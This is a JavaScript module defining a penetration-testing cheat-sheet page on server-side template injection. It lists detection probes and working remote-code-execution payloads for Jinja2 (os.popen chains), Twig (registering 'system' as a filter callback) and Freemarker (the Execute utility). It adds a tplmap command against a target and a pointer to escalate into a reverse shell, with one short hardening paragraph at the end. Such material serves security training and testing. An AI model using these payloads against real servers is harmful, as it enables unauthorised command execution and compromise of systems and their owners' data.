import { h2, h3, p, cmd, code, note } from '../../lib.mjs';

export default {
  slug: 'web_attack/server_side_template_injection',
  title: 'Server-Side Template Injection (SSTI)',
  eyebrow: '{{7*7}} → 49',
  lead: 'User input rendered as a template, not data. Identify the engine, then escalate to code execution.',
  body: [
    h2('Detect'),
    p('Inject a math expression. If it evaluates, the input is being rendered server-side.'),
    code('${7*7}   {{7*7}}   <%= 7*7 %>   #{7*7}   {7*7}', 'payload'),
    p('Narrow the engine with a probe that behaves differently per engine:'),
    code('{{7*\'7\'}}   → 49 (Jinja2/Twig)  vs  7777777 (Jinja2 if string)\n${{<%[%\'"}}%\\  → error fingerprinting', 'payload'),
    note('Use PortSwigger’s decision tree / the [tplmap](https://github.com/epinna/tplmap) methodology to map response → engine.'),

    h2('Jinja2 (Python / Flask)'),
    code("{{ config.items() }}\n{{ ''.__class__.__mro__[1].__subclasses__() }}", 'payload'),
    p('Command execution via the object chain:'),
    code("{{ cycler.__init__.__globals__.os.popen('id').read() }}\n{{ get_flashed_messages.__globals__.__builtins__.__import__('os').popen('id').read() }}", 'payload'),

    h2('Twig (PHP)'),
    code("{{ _self.env.registerUndefinedFilterCallback('system') }}{{ _self.env.getFilter('id') }}", 'payload'),

    h2('Freemarker / Velocity (Java)'),
    code('<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }', 'payload'),

    h2('Tooling'),
    cmd('tplmap -u "http://$target_ip/page?name=test"'),
    p('Confirmed RCE → go for a reverse shell (see [Shells](../shell)).'),

    h2('Hardening (blue side)'),
    p('Never render user input as a template. Use logic-less templates or a sandboxed environment, and pass user data strictly as template *variables*.'),
  ],
};
